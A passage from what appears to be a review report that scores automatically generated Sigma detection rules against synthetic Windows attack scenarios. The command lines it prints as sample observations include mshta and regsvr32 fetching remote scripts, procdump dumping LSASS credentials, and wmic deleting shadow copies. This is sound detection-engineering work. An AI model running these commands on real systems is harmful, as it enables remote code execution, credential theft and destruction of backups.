  - `D-G`: SIED TP=3 FP=0 TN=2 FN=0 | Benign FP=1/3 (Full/Appropriate aligns with TP/TN)
  - `M2_A`: SIED TP=3 FP=0 TN=2 FN=0 | Benign FP=1/3 (Full/Appropriate aligns with TP/TN)
  - `M3`: SIED TP=3 FP=0 TN=2 FN=0 | Benign FP=1/3 (Full/Appropriate aligns with TP/TN)
- **Researcher Decision:** `[ ] ACCEPT  [ ] REJECT  [ ] REVISE` (`PENDING_RESEARCHER_REVIEW`)

## G11 — `syn_02_mshta_remote_hta` (process_creation)

- **Configurations Sharing Logic (4):** `D-A | D-G | M3 | M2_B`
- **Original Security Ticket:** **MSHTA Remote HTA Execution** — Inert synthetic scenario: mshta.exe fetching and executing a remote HTA script.
- **Authorized Observations:** `[{"evidence_id": "obs-syn02_gen_01", "normalized_fields": {"Image": "C:\\Windows\\System32\\mshta.exe", "CommandLine": "mshta.exe http://198.51.100.42/update.hta"}}, {"evidence_id": "obs-syn02_gen_02", "normalized_fields": {"Image": "C:\\Windows\\SysWOW64\\mshta.exe", "CommandLine": "mshta.exe https://198.51.100.42/loader.hta"}}]`
- **Behavioral Requirements:** `[["REQ_01", "GLOBAL_REQUIRED", "mshta.exe"]]`
- **Normalized DNF:** `process_creation|commandline|contains|.hta & process_creation|image|endswith|\mshta.exe`

```yaml
title: MSHTA Remote HTA Execution
id: 8fdef3ec-38b4-5f62-8410-4d026bb1fb3b
status: experimental
description: Detect process_creation activity matching mshta.exe and .hta.
author: CTI-Detection-Engineering-Pipeline
logsource:
  category: process_creation
  product: windows
detection:
  can_0a7444ab0f:
    Image|endswith: \mshta.exe
  can_30e00f12b9:
    CommandLine|contains: .hta
  can_a108add753:
    CommandLine|contains: .hta
  can_e776ea69a6:
    Image|endswith: \mshta.exe
  condition: (can_0a7444ab0f and can_a108add753) or (can_30e00f12b9 and can_e776ea69a6)
level: informational
```

- **Claim-by-Claim Assessment:** Actor=`SATISFIED`, Action=`PARTIALLY_SATISFIED`, Target=`PARTIALLY_SATISFIED`, Context=`NOT_SATISFIED`, Telemetry=`SATISFIED`, Boolean=`SATISFIED`, Grounding=`SATISFIED`, Objective=`SATISFIED`
- **Provisional Classification:** Behavioral Alignment = **`PARTIAL`**, Detection Scope = **`OVERLY_BROAD`**
- **Missing / Unsupported Behavioral Information:** Omits remote http/https URL qualifier; matches local .hta execution and misses remote non-.hta URLs.
- **Provenance by Configuration:**
  - `D-A`: selected FLAT=4, BOTH=0, GRAPH=0; compiled FLAT=4, BOTH=0, GRAPH=0
  - `D-G`: selected FLAT=2, BOTH=2, GRAPH=0; compiled FLAT=2, BOTH=2, GRAPH=0
  - `M3`: selected FLAT=2, BOTH=2, GRAPH=0; compiled FLAT=2, BOTH=2, GRAPH=0
  - `M2_B`: selected FLAT=4, BOTH=0, GRAPH=0; compiled FLAT=4, BOTH=0, GRAPH=0
- **Separate Replay Cross-Check:**
  - `D-A`: SIED TP=1 FP=1 TN=1 FN=1 | Benign FP=N/A/N/A (Broad scope aligns with benign/SIED FPs)
  - `D-G`: SIED TP=1 FP=1 TN=1 FN=1 | Benign FP=N/A/N/A (Broad scope aligns with benign/SIED FPs)
  - `M3`: SIED TP=1 FP=1 TN=1 FN=1 | Benign FP=N/A/N/A (Broad scope aligns with benign/SIED FPs)
  - `M2_B`: SIED TP=1 FP=1 TN=1 FN=1 | Benign FP=N/A/N/A (Broad scope aligns with benign/SIED FPs)
- **Researcher Decision:** `[ ] ACCEPT  [ ] REJECT  [ ] REVISE` (`PENDING_RESEARCHER_REVIEW`)

## G12 — `syn_03_regsvr32_squiblydoo` (process_creation)

- **Configurations Sharing Logic (5):** `D-A | D-G | M2_A | M3 | M2_B`
- **Original Security Ticket:** **Regsvr32 Scriptlet Proxy Execution** — Inert synthetic scenario: regsvr32.exe loading remote scriptlet via scrobj.dll.
- **Authorized Observations:** `[{"evidence_id": "obs-syn03_gen_01", "normalized_fields": {"Image": "C:\\Windows\\System32\\regsvr32.exe", "CommandLine": "regsvr32.exe /s /n /u /i:http://198.51.100.55/calc.sct scrobj.dll"}}, {"evidence_id": "obs-syn03_gen_02", "normalized_fields": {"Image": "C:\\Windows\\SysWOW64\\regsvr32.exe", "CommandLine": "regsvr32.exe /s /u /i:https://198.51.100.55/init.sct scrobj.dll"}}]`
- **Behavioral Requirements:** `[["REQ_01", "GLOBAL_REQUIRED", "regsvr32.exe"], ["REQ_02", "GLOBAL_REQUIRED", ".dll"]]`
- **Normalized DNF:** `process_creation|commandline|contains|.dll & process_creation|image|endswith|\regsvr32.exe`

```yaml
title: Regsvr32 Scriptlet Proxy Execution
id: 446dc423-72b1-5cea-8841-be00436d34fb
status: experimental
description: Detect process_creation activity matching regsvr32.exe and .dll.
author: CTI-Detection-Engineering-Pipeline
logsource:
  category: process_creation
  product: windows
detection:
  can_0c7abe627c:
    CommandLine|contains: .dll
  can_35600b710f:
    Image|endswith: \regsvr32.exe
  can_8996070431:
    CommandLine|contains: .dll
  can_d6996b1432:
    Image|endswith: \regsvr32.exe
  condition: (can_8996070431 and can_d6996b1432) or (can_0c7abe627c and can_35600b710f)
level: informational
```

- **Claim-by-Claim Assessment:** Actor=`SATISFIED`, Action=`NOT_SATISFIED`, Target=`PARTIALLY_SATISFIED`, Context=`NOT_SATISFIED`, Telemetry=`SATISFIED`, Boolean=`SATISFIED`, Grounding=`SATISFIED`, Objective=`SATISFIED`
- **Provisional Classification:** Behavioral Alignment = **`PARTIAL`**, Detection Scope = **`OVERLY_BROAD`**
- **Missing / Unsupported Behavioral Information:** Replaces scrobj.dll + /i:http + .sct squiblydoo indicators with generic .dll substring.
- **Provenance by Configuration:**
  - `D-A`: selected FLAT=4, BOTH=0, GRAPH=0; compiled FLAT=4, BOTH=0, GRAPH=0
  - `D-G`: selected FLAT=4, BOTH=0, GRAPH=0; compiled FLAT=4, BOTH=0, GRAPH=0
  - `M2_A`: selected FLAT=4, BOTH=0, GRAPH=0; compiled FLAT=4, BOTH=0, GRAPH=0
  - `M3`: selected FLAT=4, BOTH=0, GRAPH=0; compiled FLAT=4, BOTH=0, GRAPH=0
  - `M2_B`: selected FLAT=4, BOTH=0, GRAPH=0; compiled FLAT=4, BOTH=0, GRAPH=0
- **Separate Replay Cross-Check:**
  - `D-A`: SIED TP=2 FP=1 TN=1 FN=0 | Benign FP=N/A/N/A (Broad scope aligns with benign/SIED FPs)
  - `D-G`: SIED TP=2 FP=1 TN=1 FN=0 | Benign FP=N/A/N/A (Broad scope aligns with benign/SIED FPs)
  - `M2_A`: SIED TP=2 FP=1 TN=1 FN=0 | Benign FP=N/A/N/A (Broad scope aligns with benign/SIED FPs)
  - `M3`: SIED TP=2 FP=1 TN=1 FN=0 | Benign FP=N/A/N/A (Broad scope aligns with benign/SIED FPs)
  - `M2_B`: SIED TP=2 FP=1 TN=1 FN=0 | Benign FP=N/A/N/A (Broad scope aligns with benign/SIED FPs)
- **Researcher Decision:** `[ ] ACCEPT  [ ] REJECT  [ ] REVISE` (`PENDING_RESEARCHER_REVIEW`)

## G13 — `syn_04_lsass_procdump` (process_creation)

- **Configurations Sharing Logic (4):** `D-A | D-G | M2_A | M3`
- **Original Security Ticket:** **LSASS Memory Dump via ProcDump** — Inert synthetic scenario: procdump.exe targeting lsass.exe to dump credentials.
- **Authorized Observations:** `[{"evidence_id": "obs-syn04_gen_01", "normalized_fields": {"Image": "C:\\Tools\\procdump.exe", "CommandLine": "procdump.exe -accepteula -ma lsass.exe C:\\Temp\\lsass.dmp"}}, {"evidence_id": "obs-syn04_gen_02", "normalized_fields": {"Image": "C:\\Users\\Public\\procdump64.exe", "CommandLine": "procdump64.exe -ma lsass.exe C:\\ProgramData\\mem.dmp"}}]`
- **Behavioral Requirements:** `[["REQ_01", "GLOBAL_REQUIRED", "procdump.exe"], ["REQ_02", "GLOBAL_REQUIRED", "lsass.exe"]]`
- **Normalized DNF:** `process_creation|commandline|contains|lsass.exe & process_creation|image|endswith|\procdump.exe`

```yaml
title: LSASS Memory Dump via ProcDump
id: 068a9f1a-d834-59de-b2bc-e2f4620b91ea
status: experimental
description: Detect process_creation activity matching procdump.exe and lsass.exe.
author: CTI-Detection-Engineering-Pipeline
logsource:
  category: process_creation
  product: windows
detection:
  can_0648f89643:
    Image|endswith: \procdump.exe
  can_674cab23c4:
    CommandLine|contains: lsass.exe
  condition: can_0648f89643 and can_674cab23c4
level: informational
```

- **Claim-by-Claim Assessment:** Actor=`PARTIALLY_SATISFIED`, Action=`PARTIALLY_SATISFIED`, Target=`SATISFIED`, Context=`PARTIALLY_SATISFIED`, Telemetry=`SATISFIED`, Boolean=`SATISFIED`, Grounding=`SATISFIED`, Objective=`SATISFIED`
- **Provisional Classification:** Behavioral Alignment = **`PARTIAL`**, Detection Scope = **`OVERLY_NARROW`**
- **Missing / Unsupported Behavioral Information:** Omits procdump64.exe from obs-syn04_gen_02; also misses PID-based lsass dumping without 'lsass.exe' in CommandLine.
- **Provenance by Configuration:**
  - `D-A`: selected FLAT=2, BOTH=0, GRAPH=0; compiled FLAT=2, BOTH=0, GRAPH=0
  - `D-G`: selected FLAT=1, BOTH=1, GRAPH=0; compiled FLAT=1, BOTH=1, GRAPH=0
  - `M2_A`: selected FLAT=2, BOTH=0, GRAPH=0; compiled FLAT=2, BOTH=0, GRAPH=0
  - `M3`: selected FLAT=1, BOTH=1, GRAPH=0; compiled FLAT=1, BOTH=1, GRAPH=0
- **Separate Replay Cross-Check:**
  - `D-A`: SIED TP=1 FP=0 TN=2 FN=1 | Benign FP=N/A/N/A (Narrow scope aligns with SIED FNs)
  - `D-G`: SIED TP=1 FP=0 TN=2 FN=1 | Benign FP=N/A/N/A (Narrow scope aligns with SIED FNs)
  - `M2_A`: SIED TP=1 FP=0 TN=2 FN=1 | Benign FP=N/A/N/A (Narrow scope aligns with SIED FNs)
  - `M3`: SIED TP=1 FP=0 TN=2 FN=1 | Benign FP=N/A/N/A (Narrow scope aligns with SIED FNs)
- **Researcher Decision:** `[ ] ACCEPT  [ ] REJECT  [ ] REVISE` (`PENDING_RESEARCHER_REVIEW`)

## G14 — `syn_05_wmic_shadowcopy_delete` (process_creation)

- **Configurations Sharing Logic (5):** `D-A | D-G | M2_A | M3 | M2_B`
- **Original Security Ticket:** **WMIC Shadow Copy Deletion** — Inert synthetic scenario: wmic.exe deleting Volume Shadow Copies.
- **Authorized Observations:** `[{"evidence_id": "obs-syn05_gen_01", "normalized_fields": {"Image": "C:\\Windows\\System32\\wbem\\WMIC.exe", "CommandLine": "wmic.exe shadowcopy delete /nointeractive"}}, {"evidence_id": "obs-syn05_gen_02", "normalized_fields": {"Image": "C:\\Windows\\System32\\wbem\\WMIC.exe", "CommandLine": "wmic shadowcopy delete"}}]`
- **Behavioral Requirements:** `[["REQ_01", "GLOBAL_REQUIRED", "wmic.exe"]]`
- **Normalized DNF:** `process_creation|commandline|contains|shadowcopy delete & process_creation|image|endswith|\wmic.exe`

```yaml
title: WMIC Shadow Copy Deletion
id: 067a21fe-253d-5937-9b80-ec3477f6221f
status: experimental
description: Detect process_creation activity matching WMIC.exe and Shadowcopy Delete.
author: CTI-Detection-Engineering-Pipeline
logsource:
  category: process_creation
  product: windows
detection:
  can_5410889cca:
    CommandLine|contains: Shadowcopy Delete
  can_83297f9030:
    Image|endswith: \WMIC.exe
  can_a4ca569ca9:
    Image|endswith: \WMIC.exe
  can_d9938cf275:
    CommandLine|contains: Shadowcopy Delete
  condition: (can_83297f9030 and can_d9938cf275) or (can_5410889cca and can_a4ca569ca9)
level: informational
```

- **Claim-by-Claim Assessment:** Actor=`SATISFIED`, Action=`SATISFIED`, Target=`SATISFIED`, Context=`SATISFIED`, Telemetry=`SATISFIED`, Boolean=`SATISFIED`, Grounding=`SATISFIED`, Objective=`SATISFIED`
- **Provisional Classification:** Behavioral Alignment = **`FULL`**, Detection Scope = **`APPROPRIATE`**
- **Missing / Unsupported Behavioral Information:** None for ticket and both authorized observations.
- **Provenance by Configuration:**
  - `D-A`: selected FLAT=4, BOTH=0, GRAPH=0; compiled FLAT=4, BOTH=0, GRAPH=0
  - `D-G`: selected FLAT=2, BOTH=2, GRAPH=0; compiled FLAT=2, BOTH=2, GRAPH=0
  - `M2_A`: selected FLAT=4, BOTH=0, GRAPH=0; compiled FLAT=4, BOTH=0, GRAPH=0
  - `M3`: selected FLAT=1, BOTH=1, GRAPH=0; compiled FLAT=1, BOTH=1, GRAPH=0
  - `M2_B`: selected FLAT=2, BOTH=0, GRAPH=0; compiled FLAT=2, BOTH=0, GRAPH=0
- **Separate Replay Cross-Check:**
  - `D-A`: SIED TP=2 FP=0 TN=2 FN=0 | Benign FP=N/A/N/A (Full/Appropriate aligns with TP/TN)
  - `D-G`: SIED TP=2 FP=0 TN=2 FN=0 | Benign FP=N/A/N/A (Full/Appropriate aligns with TP/TN)
  - `M2_A`: SIED TP=2 FP=0 TN=2 FN=0 | Benign FP=N/A/N/A (Full/Appropriate aligns with TP/TN)
  - `M3`: SIED TP=2 FP=0 TN=2 FN=0 | Benign FP=N/A/N/A (Full/Appropriate aligns with TP/TN)
  - `M2_B`: SIED TP=2 FP=0 TN=2 FN=0 | Benign FP=N/A/N/A (Full/Appropriate aligns with TP/TN)
- **Researcher Decision:** `[ ] ACCEPT  [ ] REJECT  [ ] REVISE` (`PENDING_RESEARCHER_REVIEW`)

## G15 — `syn_07_startup_folder_drop` (file_event)

- **Configurations Sharing Logic (3):** `M2_A | M3 | M2_B`
- **Original Security Ticket:** **Startup Folder Persistence File Drop** — Inert synthetic scenario: script engine dropping payload into Windows Startup folder.
- **Authorized Observations:** `[{"evidence_id": "obs-syn07_gen_01", "normalized_fields": {"Image": "C:\\Windows\\System32\\wscript.exe", "TargetFilename": "C:\\Users\\alice\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\updater.vbs"}}, {"evidence_id": "obs-syn07_gen_02", "normalized_fields": {"Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "TargetFilename": "C:\\ProgramData\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\sync.bat"}}]`
- **Behavioral Requirements:** `[["REQ_01", "GLOBAL_REQUIRED", "startup"]]`
- **Normalized DNF:** `file_event|image|endswith|\powershell.exe & file_event|targetfilename|contains|\start menu\programs\startup\`

```yaml
title: Startup Folder Persistence File Drop
id: 9c748230-10aa-5d0f-9ec6-6440407f90ac
status: experimental
description: Detect PowerShell execution that creates a file in the Windows Startup
  folder.
author: CTI-Detection-Engineering-Pipeline
logsource:
  category: file_event
  product: windows
detection:
  can_3eb38431e0:
    TargetFilename|contains: \Start Menu\Programs\Startup\
  can_e4a6d7a51b:
    Image|endswith: \powershell.exe
  condition: can_3eb38431e0 and can_e4a6d7a51b
level: informational
```

- **Claim-by-Claim Assessment:** Actor=`PARTIALLY_SATISFIED`, Action=`SATISFIED`, Target=`SATISFIED`, Context=`PARTIALLY_SATISFIED`, Telemetry=`SATISFIED`, Boolean=`PARTIALLY_SATISFIED`, Grounding=`SATISFIED`, Objective=`SATISFIED`
- **Provisional Classification:** Behavioral Alignment = **`PARTIAL`**, Detection Scope = **`OVERLY_NARROW`**
- **Missing / Unsupported Behavioral Information:** Omits obs-syn07_gen_01 actor wscript.exe (only matches powershell.exe dropping into Startup folder).
- **Provenance by Configuration:**
  - `M2_A`: selected FLAT=2, BOTH=0, GRAPH=0; compiled FLAT=2, BOTH=0, GRAPH=0
  - `M3`: selected FLAT=1, BOTH=1, GRAPH=0; compiled FLAT=1, BOTH=1, GRAPH=0
  - `M2_B`: selected FLAT=2, BOTH=0, GRAPH=0; compiled FLAT=2, BOTH=0, GRAPH=0
- **Separate Replay Cross-Check:**
  - `M2_A`: SIED TP=0 FP=0 TN=2 FN=2 | Benign FP=N/A/N/A (Narrow scope aligns with SIED FNs)
  - `M3`: SIED TP=0 FP=0 TN=2 FN=2 | Benign FP=N/A/N/A (Narrow scope aligns with SIED FNs)
  - `M2_B`: SIED TP=0 FP=0 TN=2 FN=2 | Benign FP=N/A/N/A (Narrow scope aligns with SIED FNs)
- **Researcher Decision:** `[ ] ACCEPT  [ ] REJECT  [ ] REVISE` (`PENDING_RESEARCHER_REVIEW`)
